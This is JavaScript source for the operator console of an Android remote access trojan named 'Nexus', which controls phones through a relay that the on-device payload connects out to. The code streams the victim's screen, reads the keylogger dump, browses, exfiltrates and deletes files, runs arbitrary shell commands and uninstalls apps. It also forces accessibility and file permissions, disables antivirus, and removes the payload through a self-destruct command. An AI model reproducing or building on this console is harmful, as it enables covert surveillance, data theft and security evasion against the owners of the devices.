/* Nexus operator console — talks the same wire protocol as the payload. */
'use strict';

/* ------------------------------------------------------------------ */
/* state                                                               */
/* ------------------------------------------------------------------ */

const S = {
  token: sessionStorage.getItem('nexus.token') || '',
  ws: null,
  devices: [],
  current: null,       // device id
  seq: 0,
  pending: new Map(),  // command id -> {resolve, reject, timer}
  files: new Map(),    // upload/download xid -> state
  screenUrl: null,
  streaming: false,
  lastFrameAt: 0,
  frameCount: 0,
  fpsTimer: null,
  shellBuf: '',
  selectedPath: null,
};

const $ = (id) => document.getElementById(id);
const el = (tag, cls, text) => {
  const n = document.createElement(tag);
  if (cls) n.className = cls;
  if (text !== undefined) n.textContent = text;
  return n;
};

/* ------------------------------------------------------------------ */
/* wire codec                                                          */
/* ------------------------------------------------------------------ */

const FRAME = { JSON: 1, SCREEN: 2, FILE: 3, SHELL: 4 };
const enc = new TextEncoder();
const dec = new TextDecoder();

function packFrame(type, headerStr, body) {
  const h = headerStr ? enc.encode(headerStr) : new Uint8Array(0);
  const b = body || new Uint8Array(0);
  const out = new Uint8Array(5 + h.length + b.length);
  out[0] = type;
  new DataView(out.buffer).setUint32(1, h.length, false);
  out.set(h, 5);
  out.set(b, 5 + h.length);
  return out;
}

function parseFrame(buf) {
  if (buf.byteLength < 5) return null;
  const dv = new DataView(buf);
  const type = dv.getUint8(0);
  const hLen = dv.getUint32(1, false);
  if (5 + hLen > buf.byteLength) return null;
  const header = hLen ? dec.decode(new Uint8Array(buf, 5, hLen)) : '';
  const body = new Uint8Array(buf, 5 + hLen);
  return { type, header, body };
}

const uid = () => (crypto.randomUUID ? crypto.randomUUID() : 'id-' + (++S.seq) + '-' + Date.now());

/* ------------------------------------------------------------------ */
/* connection                                                          */
/* ------------------------------------------------------------------ */

function connect(deviceId) {
  if (S.ws) {
    try { S.ws.onclose = null; S.ws.close(); } catch (_) {}
    S.ws = null;
  }

  const proto = location.protocol === 'https:' ? 'wss' : 'ws';
  const q = new URLSearchParams({ token: S.token });
  if (deviceId) q.set('id', deviceId);

  const ws = new WebSocket(`${proto}://${location.host}/ws/viewer?${q}`);
  ws.binaryType = 'arraybuffer';
  S.ws = ws;

  ws.onopen = () => {
    setLink(true);
    log('console connected' + (deviceId ? ` → ${deviceId}` : ''));
    if (deviceId) send({ t: 'attach', id: deviceId });
    send({ t: 'devices' });
  };

  ws.onclose = () => {
    setLink(false);
    log('console disconnected');
  };

  ws.onerror = () => setLink(false);

  ws.onmessage = (evt) => {
    if (typeof evt.data === 'string') return;
    const f = parseFrame(evt.data);
    if (!f) return;

    if (f.type === FRAME.SCREEN) return onScreenFrame(f);
    if (f.type === FRAME.FILE) return onFileFrame(f);
    if (f.type === FRAME.SHELL) return onShellFrame(f);
    if (f.type === FRAME.JSON) return onJson(f.header || dec.decode(f.body));
  };
}

function send(obj) {
  if (!S.ws || S.ws.readyState !== WebSocket.OPEN) return false;
  S.ws.send(packFrame(FRAME.JSON, '', enc.encode(JSON.stringify(obj))));
  return true;
}

function cmd(name, args, timeout = 20000) {
  return new Promise((resolve, reject) => {
    const id = uid();
    const timer = setTimeout(() => {
      S.pending.delete(id);
      reject(new Error(`${name}: timeout`));
    }, timeout);
    S.pending.set(id, { resolve, reject, timer, name });
    if (!send({ t: 'cmd', id, cmd: name, args: args || {} })) {
      clearTimeout(timer);
      S.pending.delete(id);
      reject(new Error('not connected'));
    }
  });
}

function onJson(text) {
  let m;
  try { m = JSON.parse(text); } catch (_) { return; }

  if (m.t === 'res') {
    const p = S.pending.get(m.id);
    if (!p) return;
    clearTimeout(p.timer);
    S.pending.delete(m.id);
    if (m.ok) p.resolve(m.data || {});
    else p.reject(new Error(m.error || 'command failed'));
    return;
  }

  if (m.t === 'ev') return onEvent(m.ev, m.data || {});
  if (m.t === 'ready') log('session ready');
}

function onEvent(name, data) {
  switch (name) {
    case 'devices':
      S.devices = Array.isArray(data) ? data : [];
      renderDevices();
      break;
    case 'online':
      break;
    case 'attached':
      log(`attached to ${data.id}`);
      loadDeviceMeta();
      break;
    case 'offline':
      log(`device ${data.id} went offline`);
      S.streaming = false;
      $('screenIdle').textContent = 'Device offline';
      $('screenIdle').classList.remove('hidden');
      break;
    case 'waiting':
      log(`waiting for device ${data.id} to come online`);
      break;
    case 'detached':
      log('detached: ' + (data.reason || 'replaced'));
      break;
    case 'layout':
      renderLayout(data);
      break;
    case 'shell.start':
      S.shellBuf += `\n$ ${data.cmd}\n`;
      renderShell();
      break;
    default:
      break;
  }
}

function setLink(on) {
  $('linkState').classList.toggle('on', on);
  $('linkText').textContent = on ? 'connected' : 'disconnected';
}

/* ------------------------------------------------------------------ */
/* login                                                               */
/* ------------------------------------------------------------------ */

$('loginForm').addEventListener('submit', async (e) => {
  e.preventDefault();
  const pass = $('password').value.trim();
  if (!pass) return;
  $('loginError').textContent = '';

  try {
    const r = await fetch('/api/devices', { headers: { 'X-Operator-Token': pass } });
    if (!r.ok) throw new Error('wrong password');
    const j = await r.json();
    S.token = pass;
    sessionStorage.setItem('nexus.token', pass);
    S.devices = j.devices || [];
    $('login').classList.add('hidden');
    $('app').classList.remove('hidden');
    renderDevices();
    connect(null);
  } catch (err) {
    $('loginError').textContent = String(err.message || err);
  }
});

if (S.token) {
  fetch('/api/devices', { headers: { 'X-Operator-Token': S.token } })
    .then((r) => (r.ok ? r.json() : Promise.reject(new Error('auth'))))
    .then((j) => {
      S.devices = j.devices || [];
      $('login').classList.add('hidden');
      $('app').classList.remove('hidden');
      renderDevices();
      connect(null);
    })
    .catch(() => sessionStorage.removeItem('nexus.token'));
}

/* ------------------------------------------------------------------ */
/* device list                                                         */
/* ------------------------------------------------------------------ */

function renderDevices() {
  const q = ($('deviceSearch').value || '').toLowerCase();
  const list = $('deviceList');
  list.innerHTML = '';
  $('deviceCount').textContent = String(S.devices.length);

  const rows = S.devices.filter((d) => {
    if (!q) return true;
    const m = d.meta || {};
    return [d.id, m.model, m.brand, m.ip, m.manufacturer]
      .filter(Boolean).join(' ').toLowerCase().includes(q);
  });

  if (!rows.length) {
    list.appendChild(el('p', 'muted small', 'No devices. Payload connects out to this relay.'));
    return;
  }

  for (const d of rows) {
    const m = d.meta || {};
    const row = el('div', 'device' + (d.id === S.current ? ' active' : ''));
    row.onclick = () => selectDevice(d.id);

    const top = el('div', 'name');
    top.appendChild(el('span', 'model', m.model || d.id));
    top.appendChild(el('span', 'pill' + (d.attached ? ' live' : ''), d.attached ? 'live' : 'idle'));
    row.appendChild(top);

    row.appendChild(el('div', 'id', d.id));
    row.appendChild(el('div', 'sub', [
      `SDK ${m.sdk ?? '?'}`,
      m.battery >= 0 ? `${m.battery}%` : '',
      m.network || '',
      d.rtt >= 0 ? `${d.rtt}ms` : '',
    ].filter(Boolean).join(' · ')));

    list.appendChild(row);
  }
}

$('deviceSearch').addEventListener('input', renderDevices);

function selectDevice(id) {
  S.current = id;
  S.streaming = false;
  S.shellBuf = '';
  renderShell();
  renderDevices();
  const d = S.devices.find((x) => x.id === id);
  $('deviceName').textContent = d?.meta?.model || id;
  $('deviceSub').textContent = `${id} · ${d?.meta?.release || ''} · ${d?.remote || ''}`;
  $('screenIdle').textContent = 'No stream';
  $('screenIdle').classList.remove('hidden');
  connect(id);
  loadDeviceMeta();
  loadPerms();
}

async function loadDeviceMeta() {
  try {
    const info = await cmd('device.info');
    renderMetrics(info);
    renderSysInfo(info);
    if (info.meta?.screenW && info.meta?.screenH) {
      $('screenStage').style.aspectRatio = `${info.meta.screenW} / ${info.meta.screenH}`;
    }
  } catch (_) {}
}

function renderMetrics(info) {
  const m = info.meta || {};
  $('mBatt').textContent = m.battery >= 0 ? `${m.battery}%` : '–';
  $('mNet').textContent = m.network || '–';
  $('mLock').textContent = m.locked ? 'yes' : 'no';
  $('mRtt').textContent = (info.link?.rtt ?? 0) + ' ms';
  $('mLat').textContent = (info.link?.fps ?? 0) + ' fps';
}

/* ------------------------------------------------------------------ */
/* tabs                                                                */
/* ------------------------------------------------------------------ */

document.querySelectorAll('.tab').forEach((btn) => {
  btn.onclick = () => {
    document.querySelectorAll('.tab').forEach((b) => b.classList.remove('active'));
    document.querySelectorAll('.panel').forEach((p) => p.classList.remove('active'));
    btn.classList.add('active');
    $('tab-' + btn.dataset.tab).classList.add('active');
    onTabOpen(btn.dataset.tab);
  };
});

function onTabOpen(tab) {
  if (!S.current) return;
  if (tab === 'files') loadFiles($('fsPath').value || '/sdcard');
  if (tab === 'apps') loadApps();
  if (tab === 'keylog') loadKeylog();
  if (tab === 'perms') loadPerms();
  if (tab === 'system') loadSystem();
}

/* ------------------------------------------------------------------ */
/* screen                                                              */
/* ------------------------------------------------------------------ */

function onScreenFrame(f) {
  let head = {};
  try { head = f.header ? JSON.parse(f.header) : {}; } catch (_) {}

  if (head.shot) {
    const url = URL.createObjectURL(new Blob([f.body], { type: 'image/jpeg' }));
    const box = $('fsPreview');
    box.innerHTML = '';
    const img = el('img');
    img.src = url;
    box.appendChild(img);
    document.querySelector('.tab[data-tab="files"]')?.click();
    log('screenshot captured');
    return;
  }

  const url = URL.createObjectURL(new Blob([f.body], { type: 'image/jpeg' }));
  const img = $('screenFrame');
  img.onload = () => {
    if (S.screenUrl) URL.revokeObjectURL(S.screenUrl);
    S.screenUrl = url;
  };
  img.src = url;

  $('screenIdle').classList.add('hidden');
  S.lastFrameAt = performance.now();
  S.frameCount++;
}

function startFpsMeter() {
  if (S.fpsTimer) return;
  S.fpsTimer = setInterval(() => {
    const fps = S.frameCount;
    S.frameCount = 0;
    $('mLat').textContent = fps + ' fps';
    $('mFps').textContent = String(fps);
    if (S.streaming && performance.now() - S.lastFrameAt > 8000) {
      $('screenIdle').textContent = 'Stream stalled — device may be asleep';
      $('screenIdle').classList.remove('hidden');
    }
  }, 1000);
}

$('btnStream').onclick = async () => {
  if (!S.current) return;
  try {
    if (!S.streaming) {
      const res = await cmd('screen.start', {
        fps: Number($('fps').value),
        quality: Number($('quality').value),
        maxWidth: 720,
      });
      S.streaming = true;
      $('btnStream').textContent = 'Stop stream';
      startFpsMeter();
      log('screen.start → ' + JSON.stringify(res));
    } else {
      await cmd('screen.stop');
      S.streaming = false;
      $('btnStream').textContent = 'Start stream';
      $('screenIdle').textContent = 'No stream';
      $('screenIdle').classList.remove('hidden');
    }
  } catch (e) {
    log('screen: ' + e.message);
  }
};

$('btnShot').onclick = async () => {
  try {
    await cmd('screen.screenshot', { quality: 90 });
  } catch (e) {
    log('screenshot: ' + e.message);
  }
};

$('quality').oninput = () => { $('qOut').textContent = $('quality').value; };
$('fps').oninput = () => { $('fpsOut').textContent = $('fps').value; };

$('quality').onchange = () => cmd('screen.config', { quality: Number($('quality').value) }).catch(() => {});
$('fps').onchange = () => cmd('screen.config', { fps: Number($('fps').value) }).catch(() => {});

document.querySelectorAll('[data-nav]').forEach((b) => {
  b.onclick = () => cmd('input.nav', { action: b.dataset.nav }).catch((e) => log(e.message));
});
document.querySelectorAll('[data-power]').forEach((b) => {
  b.onclick = () => cmd('input.power', { action: b.dataset.power }).catch((e) => log(e.message));
});
document.querySelectorAll('[data-vol]').forEach((b) => {
  b.onclick = () => cmd('input.volume', { dir: b.dataset.vol }).catch((e) => log(e.message));
});

$('btnSendText').onclick = () => {
  const text = $('textInput').value;
  if (!text) return;
  cmd('input.text', { text }).then(() => { $('textInput').value = ''; }).catch((e) => log(e.message));
};

/* pointer → normalized device coordinates */
(function bindScreenInput() {
  const stage = $('screenStage');
  let down = null;

  const norm = (ev) => {
    const r = stage.getBoundingClientRect();
    return {
      x: Math.min(1, Math.max(0, (ev.clientX - r.left) / r.width)),
      y: Math.min(1, Math.max(0, (ev.clientY - r.top) / r.height)),
    };
  };

  stage.addEventListener('pointerdown', (ev) => {
    if (!S.current) return;
    stage.setPointerCapture(ev.pointerId);
    down = { ...norm(ev), t: performance.now(), moved: false, pts: [norm(ev)] };
  });

  stage.addEventListener('pointermove', (ev) => {
    if (!down) return;
    const p = norm(ev);
    if (Math.hypot(p.x - down.x, p.y - down.y) > 0.004) down.moved = true;
    down.pts.push(p);
  });

  stage.addEventListener('pointerup', (ev) => {
    if (!down) return;
    const up = norm(ev);
    const dt = performance.now() - down.t;
    const dist = Math.hypot(up.x - down.x, up.y - down.y);

    if (!down.moved && dist < 0.01) {
      if (dt > 600) cmd('input.long', { x: up.x, y: up.y, ms: Math.round(dt) }).catch(() => {});
      else cmd('input.tap', { x: up.x, y: up.y }).catch(() => {});
    } else {
      const path = down.pts.length > 2 && down.pts.length < 60
        ? down.pts.map((p) => [p.x, p.y])
        : null;
      if (path) {
        cmd('input.path', { points: path, duration: Math.max(60, Math.round(dt)) }).catch(() => {});
      } else {
        cmd('input.swipe', {
          x1: down.x, y1: down.y, x2: up.x, y2: up.y,
          duration: Math.max(60, Math.round(dt)),
        }).catch(() => {});
      }
    }
    down = null;
  });

  stage.addEventListener('wheel', (ev) => {
    if (!S.current) return;
    ev.preventDefault();
    const p = norm(ev);
    cmd('input.wheel', { x: p.x, y: p.y, dir: ev.deltaY > 0 ? 1 : -1, amount: 1 }).catch(() => {});
  }, { passive: false });
})();

/* ------------------------------------------------------------------ */
/* files                                                               */
/* ------------------------------------------------------------------ */

function fmtSize(n) {
  if (n === undefined || n < 0) return '';
  if (n < 1024) return n + ' B';
  if (n < 1048576) return (n / 1024).toFixed(1) + ' KB';
  if (n < 1073741824) return (n / 1048576).toFixed(1) + ' MB';
  return (n / 1073741824).toFixed(2) + ' GB';
}

async function loadFiles(path) {
  try {
    const r = await cmd('fs.list', { path, hidden: $('fsHidden').checked });
    S.selectedPath = path;
    $('fsPath').value = path;
    renderFiles(r);
  } catch (e) {
    log('fs.list: ' + e.message);
  }
}

function renderFiles(r) {
  const list = $('fsList');
  list.innerHTML = '';

  const parent = el('div', 'fs-row');
  parent.innerHTML = '<span class="ico">↰</span><span class="nm">..</span>';
  parent.onclick = () => {
    const parts = (r.path || '/sdcard').split('/').filter(Boolean);
    parts.pop();
    loadFiles('/' + parts.join('/'));
  };
  list.appendChild(parent);

  for (const e of (r.entries || [])) {
    const row = el('div', 'fs-row');
    row.appendChild(el('span', 'ico', e.dir ? '📁' : '📄'));
    const nm = el('span', 'nm', e.name);
    row.appendChild(nm);
    row.appendChild(el('span', 'sz', e.dir ? '' : fmtSize(e.size)));

    const ops = el('div', 'ops');
    if (e.dir) {
      const open = el('button', '', 'Open');
      open.onclick = (ev) => { ev.stopPropagation(); loadFiles(e.path); };
      ops.appendChild(open);
    } else {
      const dl = el('button', '', 'Get');
      dl.onclick = (ev) => { ev.stopPropagation(); download(e.path); };
      ops.appendChild(dl);
      const pv = el('button', '', 'Preview');
      pv.onclick = (ev) => { ev.stopPropagation(); preview(e.path); };
      ops.appendChild(pv);
    }
    const del = el('button', 'danger', 'Del');
    del.onclick = (ev) => { ev.stopPropagation(); removePath(e.path); };
    ops.appendChild(del);
    row.appendChild(ops);

    row.onclick = () => { if (e.dir) loadFiles(e.path); else preview(e.path); };
    list.appendChild(row);
  }
}

async function download(path) {
  const xid = 'dl-' + Date.now();
  S.files.set(xid, { chunks: [], path });
  try {
    await cmd('fs.download', { path, _xid: xid }, 300000);
  } catch (e) {
    log('download: ' + e.message);
  }
}

async function preview(path) {
  try {
    const st = await cmd('fs.stat', { path });
    const box = $('fsPreview');
    box.innerHTML = '';
    const mime = st.mime || '';
    if (mime.startsWith('image/') || /\.(jpe?g|png|gif|webp|bmp)$/i.test(path)) {
      // The relay never touches file bytes: pull them from the device.
      downloadToBox(path, box, 'img');
    } else if (mime.startsWith('video/') || /\.(mp4|mkv|webm|3gp)$/i.test(path)) {
      downloadToBox(path, box, 'video');
    } else {
      box.appendChild(el('p', 'muted small', `${path}\n${fmtSize(st.size)}`));
    }
  } catch (e) {
    log('preview: ' + e.message);
  }
}

async function downloadToBox(path, box, kind) {
  try {
    const res = await cmd('fs.download', { path }, 300000);
    box.innerHTML = '';
    const blob = S.lastDownload;
    if (!blob) {
      box.appendChild(el('p', 'muted small', 'transfer failed'));
      return;
    }
    const url = URL.createObjectURL(blob);
    const node = document.createElement(kind);
    node.src = url;
    node.controls = kind === 'video';
    box.appendChild(node);
    log(`preview ready: ${res.path} (${fmtSize(res.size)})`);
  } catch (e) {
    log('preview: ' + e.message);
  }
}

async function removePath(path) {
  try {
    const r = await cmd('fs.delete', { path });
    log(`deleted: ${(r.removed || []).join(', ')}${(r.failed || []).length ? ' failed: ' + r.failed.join(', ') : ''}`);
    loadFiles($('fsPath').value);
  } catch (e) {
    log('delete: ' + e.message);
  }
}

function onFileFrame(f) {
  let head = {};
  try { head = JSON.parse(f.header || '{}'); } catch (_) {}
  if (!head.xid) return;

  // The device picks the xid for downloads, so a frame can arrive before the
  // console has a bucket for it — adopt it on the fly.
  let st = S.files.get(head.xid);
  if (!st) {
    st = { chunks: [], path: head.path };
    S.files.set(head.xid, st);
  }
  st.chunks.push(f.body.slice());
  if (head.eof) {
    S.files.delete(head.xid);
    const blob = new Blob(st.chunks, { type: 'application/octet-stream' });
    S.lastDownload = blob;
    const a = document.createElement('a');
    a.href = URL.createObjectURL(blob);
    a.download = (head.path || 'file').split('/').pop();
    a.click();
    log(`downloaded ${head.path} (${fmtSize(blob.size)})`);
  }
}

$('fsGo').onclick = () => loadFiles($('fsPath').value);

async function uploadFile(file) {
  const dir = ($('fsPath').value || '/sdcard').replace(/\/+$/, '');
  try {
    const begin = await cmd('fs.upload.begin', { path: `${dir}/${file.name}`, size: file.size });
    const chunk = begin.chunk || 131072;
    for (let off = 0; off < file.size; off += chunk) {
      if (!S.ws || S.ws.readyState !== WebSocket.OPEN) throw new Error('link down');
      const slice = new Uint8Array(await file.slice(off, off + chunk).arrayBuffer());
      S.ws.send(packFrame(FRAME.FILE, JSON.stringify({ xid: begin.xid, off }), slice));
    }
    const done = await cmd('fs.upload.end', { xid: begin.xid }, 180000);
    log(`uploaded ${done.path} (${fmtSize(done.size)})`);
    loadFiles(dir);
  } catch (e) {
    log('upload: ' + e.message);
  }
}

$('fsUploadBtn').onclick = () => $('fsUpload').click();
$('fsUpload').onchange = (ev) => {
  const f = ev.target.files?.[0];
  if (f) uploadFile(f);
  ev.target.value = '';
};
$('fsUp').onclick = () => {
  const parts = ($('fsPath').value || '/sdcard').split('/').filter(Boolean);
  parts.pop();
  loadFiles('/' + parts.join('/'));
};
$('fsHidden').onchange = () => loadFiles($('fsPath').value);
$('fsArchive').onclick = async () => {
  if (!S.selectedPath) return;
  try {
    const r = await cmd('fs.archive', { paths: [S.selectedPath] }, 300000);
    log('archive: ' + JSON.stringify(r));
    loadFiles($('fsPath').value);
  } catch (e) {
    log('archive: ' + e.message);
  }
};

/* ------------------------------------------------------------------ */
/* apps                                                                */
/* ------------------------------------------------------------------ */

let appCache = [];

async function loadApps() {
  try {
    const r = await cmd('app.list', { system: $('appSystem').checked, icons: true, iconPx: 64 }, 60000);
    appCache = r.apps || [];
    renderApps();
  } catch (e) {
    log('app.list: ' + e.message);
  }
}

function renderApps() {
  const q = ($('appSearch').value || '').toLowerCase();
  const list = $('appList');
  list.innerHTML = '';

  const rows = appCache.filter((a) => !q || a.label.toLowerCase().includes(q) || a.pkg.toLowerCase().includes(q));
  for (const a of rows.slice(0, 600)) {
    const row = el('div', 'app-row');
    const icon = document.createElement('img');
    icon.className = 'icon';
    icon.src = a.icon ? 'data:image/png;base64,' + a.icon : '';
    row.appendChild(icon);

    const nm = el('div', 'nm');
    nm.appendChild(el('div', '', a.label || a.pkg));
    nm.appendChild(el('div', 'pkg', a.pkg + (a.version ? ' · v' + a.version : '')));
    row.appendChild(nm);

    const ops = el('div', 'ops');
    const open = el('button', '', 'Open');
    open.onclick = () => cmd('app.launch', { pkg: a.pkg }).catch((e) => log(e.message));
    ops.appendChild(open);
    const stop = el('button', '', 'Stop');
    stop.onclick = () => cmd('app.stop', { pkg: a.pkg }).catch((e) => log(e.message));
    ops.appendChild(stop);
    const un = el('button', 'danger', 'Uninstall');
    un.onclick = () => cmd('app.uninstall', { pkg: a.pkg }).catch((e) => log(e.message));
    ops.appendChild(un);
    row.appendChild(ops);

    list.appendChild(row);
  }
}

$('appSearch').oninput = renderApps;
$('appSystem').onchange = loadApps;
$('appReload').onclick = loadApps;

/* ------------------------------------------------------------------ */
/* shell                                                               */
/* ------------------------------------------------------------------ */

function renderShell() {
  const out = $('shellOut');
  out.textContent = S.shellBuf;
  out.scrollTop = out.scrollHeight;
}

function onShellFrame(f) {
  let head = {};
  try { head = JSON.parse(f.header || '{}'); } catch (_) {}
  if (head.ch === 'err') return;
  S.shellBuf += dec.decode(f.body);
  renderShell();
}

async function runShell() {
  const command = $('shellCmd').value.trim();
  if (!command) return;
  S.shellBuf += `\n$ ${command}\n`;
  renderShell();
  $('shellCmd').value = '';
  try {
    const r = await cmd('shell.exec', { cmd: command, timeout: 60000 }, 120000);
    S.shellBuf += `\n[exit ${r.code}${r.timedOut ? ', timed out' : ''}]\n`;
  } catch (e) {
    S.shellBuf += `\n[error: ${e.message}]\n`;
  }
  renderShell();
}

$('shellRun').onclick = runShell;
$('shellCmd').addEventListener('keydown', (e) => { if (e.key === 'Enter') runShell(); });
$('shellClear').onclick = () => { S.shellBuf = ''; renderShell(); };

/* ------------------------------------------------------------------ */
/* keylog                                                              */
/* ------------------------------------------------------------------ */

async function loadKeylog() {
  try {
    const r = await cmd('keylog.dump', {
      limit: 500,
      query: $('keyQuery').value || '',
    });
    renderKeylog(r.events || []);
  } catch (e) {
    log('keylog: ' + e.message);
  }
}

function renderKeylog(events) {
  const list = $('keyList');
  list.innerHTML = '';
  for (const e of events.slice().reverse()) {
    const row = el('div', 'key-row');
    row.appendChild(el('span', 't', new Date(e.ts).toLocaleTimeString()));
    row.appendChild(el('span', 'k', e.kind || ''));
    row.appendChild(el('span', 'p', e.pkg || ''));
    row.appendChild(el('span', 'x', e.text || e.desc || e.hint || ''));
    list.appendChild(row);
  }
  if (!events.length) list.appendChild(el('p', 'muted small', 'No events captured yet.'));
}

$('keyReload').onclick = loadKeylog;
$('keyQuery').oninput = () => { clearTimeout(window._kq); window._kq = setTimeout(loadKeylog, 250); };
$('keyClear').onclick = () => cmd('keylog.clear').then(loadKeylog).catch((e) => log(e.message));

/* ------------------------------------------------------------------ */
/* permissions                                                         */
/* ------------------------------------------------------------------ */

async function loadPerms() {
  try {
    const st = await cmd('perm.state');
    const box = $('permStatus');
    box.innerHTML = '';
    const put = (k, v) => {
      box.appendChild(el('span', '', k));
      box.appendChild(el('b', '', String(v)));
    };
    put('accessibility', st.accessibility);
    put('connected', st.accessibilityConnected);
    put('all files', st.allFiles);
    put('overlay', st.overlay);
    put('battery optimized', st.batteryOptimized);
    put('sdk', st.sdk);
    put('manufacturer', st.manufacturer);
    put('assist', st.assist);
  } catch (e) {
    log('perm.state: ' + e.message);
  }
}

document.querySelectorAll('[data-perm]').forEach((b) => {
  b.onclick = () => cmd('perm.open', { which: b.dataset.perm }).catch((e) => log(e.message));
});

$('permPrompt').onclick = () => cmd('perm.prompt', { auto: true })
  .then((r) => { log('setup screen: ' + JSON.stringify(r)); loadPerms(); })
  .catch((e) => log(e.message));

$('permArm').onclick = () => cmd('perm.grant', { which: 'files', window: 45000 })
  .then((r) => log('armed: ' + JSON.stringify(r))).catch((e) => log(e.message));
$('permExit').onclick = () => cmd('perm.exit').catch((e) => log(e.message));
$('permReassert').onclick = () => cmd('perm.reassert').then((r) => log('reassert: ' + JSON.stringify(r)))
  .catch((e) => log(e.message));

$('radarShow').onclick = async () => {
  try {
    const r = await cmd('radar.show', {
      alpha: Number($('radarAlpha').value) / 100,
      textSize: 10,
      text: true,
      boxes: true,
      stream: true,
    });
    log('radar: ' + JSON.stringify(r));
  } catch (e) {
    log('radar: ' + e.message);
  }
};
$('radarHide').onclick = () => cmd('radar.hide').catch((e) => log(e.message));
$('radarDump').onclick = async () => {
  try {
    const d = await cmd('layout.dump', { maxNodes: 400 });
    renderLayout(d);
  } catch (e) {
    log('layout: ' + e.message);
  }
};
$('radarAlpha').oninput = () => { $('radarAlphaOut').textContent = ($('radarAlpha').value / 100).toFixed(2); };

function renderLayout(d) {
  const lines = (d.nodes || []).slice(0, 300).map((n) => {
    const b = n.b || [];
    const t = (n.t || n.d || '').trim();
    return `${String(n.c || '').padEnd(22)} [${b.join(',')}]${t ? '  ' + t : ''}`;
  });
  $('layoutOut').textContent =
    `pkg: ${d.pkg || '–'}\nactivity: ${d.activity || '–'}\nnodes: ${d.count || 0}\n\n` + lines.join('\n');
}

/* ------------------------------------------------------------------ */
/* system                                                              */
/* ------------------------------------------------------------------ */

async function loadSystem() {
  try {
    const info = await cmd('system.info');
    renderSysInfo(info);
    renderToggles(info.toggles || {});
  } catch (e) {
    log('system.info: ' + e.message);
  }
}

function renderSysInfo(info) {
  const box = $('sysInfo');
  if (!box) return;
  box.innerHTML = '';
  const put = (k, v) => {
    box.appendChild(el('span', '', k));
    box.appendChild(el('b', '', v === undefined || v === null ? '–' : String(v)));
  };
  put('root', info.root);
  put('selinux', info.selinux);
  put('kernel', info.kernel);
  put('sdk', info.sdk);
  put('security patch', info.securityPatch);
  put('locale', info.locale);
  put('timezone', info.tz);
  put('battery', `${info.battery}%${info.charging ? ' ⚡' : ''}`);
  put('screen on', info.screenOn);
  put('locked', info.locked);
  put('uptime', Math.round((info.uptimeMs || 0) / 60000) + ' min');
}

function renderToggles(t) {
  const box = $('sysToggles');
  box.innerHTML = '';
  for (const [key, val] of Object.entries(t)) {
    const b = el('button', 'ghost' + (val ? ' on' : ''));
    b.appendChild(el('span', '', key));
    b.appendChild(el('span', '', val ? 'ON' : 'off'));
    b.onclick = async () => {
      try {
        await cmd('system.toggle', { what: key, on: !val }, 30000);
        setTimeout(loadSystem, 400);
      } catch (e) {
        log('toggle ' + key + ': ' + e.message);
      }
    };
    box.appendChild(b);
  }
}

document.querySelectorAll('[data-syspower]').forEach((b) => {
  b.onclick = async () => {
    try {
      const r = await cmd('system.power', { action: b.dataset.syspower }, 30000);
      log('power ' + b.dataset.syspower + ': ' + JSON.stringify(r));
    } catch (e) {
      log('power: ' + e.message);
    }
  };
});

$('avScan').onclick = async () => {
  try {
    const r = await cmd('system.av', { disable: false }, 60000);
    $('sysOut').textContent = JSON.stringify(r, null, 2);
  } catch (e) {
    $('sysOut').textContent = e.message;
  }
};

$('avDisable').onclick = async () => {
  try {
    const r = await cmd('system.av', { disable: true }, 120000);
    $('sysOut').textContent = JSON.stringify(r, null, 2);
  } catch (e) {
    $('sysOut').textContent = e.message;
  }
};

$('selfDestruct').onclick = async () => {
  if (!confirm('Uninstall the payload from this device?')) return;
  try {
    const r = await cmd('system.selfdestruct', {}, 30000);
    $('sysOut').textContent = JSON.stringify(r, null, 2);
  } catch (e) {
    $('sysOut').textContent = e.message;
  }
};

/* ------------------------------------------------------------------ */
/* log                                                                 */
/* ------------------------------------------------------------------ */

function log(msg) {
  const out = $('logOut');
  if (!out) return;
  const t = new Date().toLocaleTimeString();
  out.textContent += `[${t}] ${msg}\n`;
  out.scrollTop = out.scrollHeight;
  if (document.querySelector('.tab[data-tab="log"]')?.classList.contains('active') === false) {
    // keep the tab quiet when hidden; the badge would be noise
  }
}

/* periodic metadata refresh so the dashboard stays truthful */
setInterval(() => {
  if (!S.current) return;
  cmd('device.stats', {}, 8000).then((s) => {
    $('mRtt').textContent = (s.rtt ?? 0) + ' ms';
    $('mFps').textContent = String(s.fps ?? 0);
    const d = S.devices.find((x) => x.id === S.current);
    if (d) d.rtt = s.rtt;
  }).catch(() => {});
}, 10000);
